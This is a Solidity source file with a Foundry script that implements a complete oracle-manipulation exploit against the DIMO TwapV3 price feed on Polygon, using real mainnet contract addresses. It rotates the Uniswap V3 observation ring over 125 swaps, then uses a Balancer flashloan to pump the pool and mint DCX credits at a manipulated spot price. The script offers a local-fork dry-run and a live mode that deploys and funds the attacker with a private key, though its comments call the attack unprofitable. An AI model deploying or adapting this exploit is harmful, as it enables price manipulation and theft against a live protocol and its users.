// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Script.sol";
import {console2} from "forge-std/console2.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWMATIC is IERC20 { function deposit() external payable; function withdraw(uint256) external; }
interface IUniV3Pool {
    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data) external returns (int256, int256);
    function observe(uint32[] calldata) external view returns (int56[] memory, uint160[] memory);
    function slot0() external view returns (uint160, int24, uint16, uint16, uint16, uint8, bool);
}
interface ITwapV3 { function getAmountUsdPerToken() external returns (uint256, uint256); }
interface IDimoCredit { function mint(address, uint256, bytes calldata) external; function receiver() external view returns (address); }
interface IBalancerVault { function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData) external; }

/// @title DimoAttackHelper
/// @notice Auditable executor for EX-191 DIMO TwapV3 fallback exploit. Deployed on Polygon PoS (chain id 137).
///         The exploit requires 125 tick-moving swaps in distinct blocks to rotate the Uniswap V3 observation ring
///         and trip TwapV3's catch-fallback to slot0, then one atomic Balancer V2 flashloan tx that pumps the pool,
///         mints DCX via DimoCredit.mint, reverses the swap and repays the flashloan.
///         NO-GO economics: DCX is non-transferable and has no on-chain exit; this contract is for auditability only.
contract DimoAttackHelper {
    address payable public immutable owner;
    IWMATIC constant WMATIC = IWMATIC(0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270);
    IERC20 constant DIMO = IERC20(0xE261D618a959aFfFd53168Cd07D12E37B26761db);
    IUniV3Pool constant POOL = IUniV3Pool(0x41e64a5Bc929fA8E6a9C8d7E3b81A13b21Ff3045);
    IDimoCredit constant DCX = IDimoCredit(0x7186F9aC35d24c9a4cf1E58a797c04DF1b334322);
    IBalancerVault constant VAULT = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    uint160 constant MIN_SQRT = 4295128740;
    uint160 constant MAX_SQRT = 1461446703485210103287273052203988822378723970341;
    uint256 public constant PUMP_WMATIC = 300_000 ether;
    uint256 public constant DIMO_SELL_LEG = 80 ether;
    uint256 public constant WMATIC_BUY_LEG = 15 ether;
    uint256 public constant INITIAL_BUY_WMATIC = 1000 ether;

    uint256 public lastMintedDcx;
    uint256 public lastDimoPaid;

    constructor() { owner = payable(msg.sender); }
    modifier onlyOwner() { require(msg.sender == owner, "owner"); _; }
    receive() external payable {}

    function uniswapV3SwapCallback(int256 a0, int256 a1, bytes calldata) external {
        require(msg.sender == address(POOL), "pool");
        if (a0 > 0) WMATIC.transfer(msg.sender, uint256(a0));
        if (a1 > 0) DIMO.transfer(msg.sender, uint256(a1));
    }

    function _swap(bool zeroForOne, int256 amount) internal returns (int256, int256) {
        uint160 limit = zeroForOne ? MIN_SQRT + 1 : MAX_SQRT - 1;
        return POOL.swap(address(this), zeroForOne, amount, limit, "");
    }

    /// @notice Wrap msg.value into WMATIC, approve inputs, and buy the initial DIMO inventory with 1000 WMATIC.
    function fundAndStart() external payable onlyOwner {
        require(msg.value >= 2000 ether, "need >=2000 POL");
        WMATIC.deposit{value: msg.value}();
        WMATIC.approve(address(POOL), type(uint256).max);
        DIMO.approve(address(POOL), type(uint256).max);
        DIMO.approve(address(DCX), type(uint256).max);
        _swap(true, int256(INITIAL_BUY_WMATIC));
    }

    /// @notice One rotation swap. Call exactly once per new block for i = 0..124 (each call must be in a distinct block).
    function rotateStep(uint256 i) external onlyOwner {
        if (i % 2 == 0) { _swap(false, int256(DIMO_SELL_LEG)); }
        else { _swap(true, int256(WMATIC_BUY_LEG)); }
    }

    /// @notice Wrap extra POL into WMATIC to cover the ~1,900 WMATIC repayment shortfall of the flashloan tx.
    function fundBuffer() external payable onlyOwner { WMATIC.deposit{value: msg.value}(); }

    /// @notice Final atomic tx: Balancer flashloan 300,000 WMATIC, pump, mint `credits`, reverse, repay fee 0.
    function finalize(uint256 credits) external onlyOwner {
        address[] memory tokens = new address[](1); tokens[0] = address(WMATIC);
        uint256[] memory amounts = new uint256[](1); amounts[0] = PUMP_WMATIC;
        VAULT.flashLoan(address(this), tokens, amounts, abi.encode(credits));
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory feeAmounts, bytes memory userData) external {
        require(msg.sender == address(VAULT), "vault");
        uint256 credits = abi.decode(userData, (uint256));
        _swap(true, int256(amounts[0]));
        uint256 dimoBefore = DIMO.balanceOf(DCX.receiver());
        DCX.mint(owner, credits, "");
        lastDimoPaid = DIMO.balanceOf(DCX.receiver()) - dimoBefore;
        lastMintedDcx = credits;
        _swap(false, int256(DIMO.balanceOf(address(this))));
        WMATIC.transfer(address(VAULT), amounts[0] + feeAmounts[0]);
    }

    function sweep(address payable to) external onlyOwner {
        uint256 w = WMATIC.balanceOf(address(this));
        uint256 d = DIMO.balanceOf(address(this));
        if (w > 0) WMATIC.transfer(to, w);
        if (d > 0) DIMO.transfer(to, d);
        (bool ok,) = to.call{value: address(this).balance}(""); require(ok, "eth");
    }
}

/// @notice EX-191 broadcast/simulation script. Default mode is a full local-fork dry-run (no keys needed).
///         Live broadcast requires CONFIRM_BROADCAST=YES, PRIVATE_KEY env, and --broadcast; live mode only deploys
///         DimoAttackHelper and funds the initial 2000 POL; remaining 125 block-spaced steps are documented in README.
///         Verdict is NO-GO (DCX non-transferable, no cash exit) - do not broadcast for profit.
contract BroadcastDimo is Script {
    uint256 constant POLYGON_PIN = 99624301;

    function run() external {
        bool confirm = keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("NO")))) == keccak256(bytes("YES"));
        string memory rpc = vm.envOr("RPC_URL", string(""));
        if (confirm) {
            require(bytes(rpc).length > 0, "RPC_URL required");
            uint256 pk = vm.envUint("PRIVATE_KEY");
            vm.startBroadcast(pk);
            DimoAttackHelper liveHelper = new DimoAttackHelper();
            liveHelper.fundAndStart{value: 2000 ether}();
            vm.stopBroadcast();
            console2.log("Broadcast deployed helper", address(liveHelper));
            return;
        }
        // Dry-run: reproduce full exploit on local fork at pinned block with cheat-funded actor.
        require(bytes(rpc).length > 0, "RPC_URL required");
        vm.createSelectFork(rpc, POLYGON_PIN);
        address actor = address(0xBEEF);
        vm.deal(actor, 5000 ether);
        vm.prank(actor);
        DimoAttackHelper helper = new DimoAttackHelper();
        vm.prank(actor);
        helper.fundAndStart{value: 2000 ether}();
        for (uint256 i = 0; i < 125; i++) {
            vm.roll(block.number + 1);
            vm.warp(block.timestamp + 2);
            vm.prank(actor);
            helper.rotateStep(i);
        }
        uint32[] memory secs = new uint32[](2); secs[0] = 1800; secs[1] = 0;
        bool reverted;
        try IUniV3Pool(0x41e64a5Bc929fA8E6a9C8d7E3b81A13b21Ff3045).observe(secs) {} catch { reverted = true; }
        require(reverted, "observe did not revert: rotation failed");
        (uint256 beforePrice,) = ITwapV3(0x9F69397e4DA560A5189d8cEC1f2c0B6354d48c01).getAmountUsdPerToken();
        console2.log("observe(1800) reverted; fallback spot USD/DIMO", beforePrice);
        vm.prank(actor);
        helper.fundBuffer{value: 2000 ether}();
        vm.prank(actor);
        helper.finalize(1_000_000 ether);
        console2.log("DCX minted (18 decimals)", helper.lastMintedDcx());
        console2.log("DIMO paid to receiver", helper.lastDimoPaid());
        console2.log("WMATIC dust left in helper", IERC20(0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270).balanceOf(address(helper)));
        console2.log("NO-GO: DCX non-transferable/no exit; dry-run only");
    }
}
